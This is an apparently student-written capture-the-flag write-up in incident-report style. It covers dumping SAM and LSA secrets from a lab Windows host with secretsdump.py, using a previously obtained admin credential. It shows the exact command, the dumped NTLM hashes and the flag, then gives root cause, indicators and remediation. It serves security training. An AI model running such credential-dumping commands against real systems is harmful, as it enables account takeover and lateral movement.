---
subtitle: Catastrophic failure
Type of vulnerabilities: Credential dumping (SAM/LSA secrets) T1003.002 / T1003.004
author: Menoret Titouan, Hamet Hugo
---

## Executive Summary

Starting from a local administrator account obtained previously (`a.nozer:F3nR1rS3c!`), a full dump of the local secrets (SAM + LSA Secrets) revealed the NTLM hash of the `Administrator` account as well as a secret directly containing the flag.

## Investigation & Technical Analysis

### Technical Incident Overview

Dump of the local secrets (SAM and LSA Secrets) of an already compromised machine, directly revealing the flag stored as an LSA secret.

### Scope & Methodology

> **Prerequisites:**  
> -> Having solved Instructions unclear (`a.nozer:F3nR1rS3c!`, admin on ARGOS)  
> -> Scope: `10.42.0.0/24`

Tools used: `secretsdump.py`

### Attack Chain & Detailed Findings

Using `a.nozer`'s credentials (local admin on ARGOS, obtained in [Instructions unclear](Instructions%20unclear.md)), we dump the full set of local secrets of the machine ([T1003.002 / T1003.004]):

```
$ secretsdump.py 'HOUNDLABS.EPI/a.nozer:F3nR1rS3c!@10.42.0.102'

[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:fafb12f22417628bb6422e9bb8686f5c:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
WDAGUtilityAccount:504:aad3b435b51404eeaad3b435b51404ee:c1745be592eae4800326b292c52f79c6:::

[*] Dumping LSA Secrets
[*] DefaultPassword
.\flag4:EPI{DumP1nG_H45h3s_L1k3_4_B0ss}
[*] Cleaning up...
```

This reveals the LSA secrets of the machine, among which a `DefaultPassword` entry directly contains the flag — this is what we focus on for this flag.

✅ The flag is therefore obtained directly during the secrets dump.

For the continuation of this secret's exploitation, see [Baton passer](Baton%20passer.md).

### Root Cause Analysis

An LSA secret stored in cleartext, masquerading as a password, directly contains the flag, and is readable by any account with local administrator rights.

### Indicators of Compromise

- Account used: `a.nozer`
- Exposed LSA secret: `DefaultPassword` (contains the flag)

## Impact Analysis

Estimated CVSS: **High (7.2)** (AV:N/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H)

## Remediation & Recommendations

- Never store secrets in cleartext in system locations intended for LSA secrets.
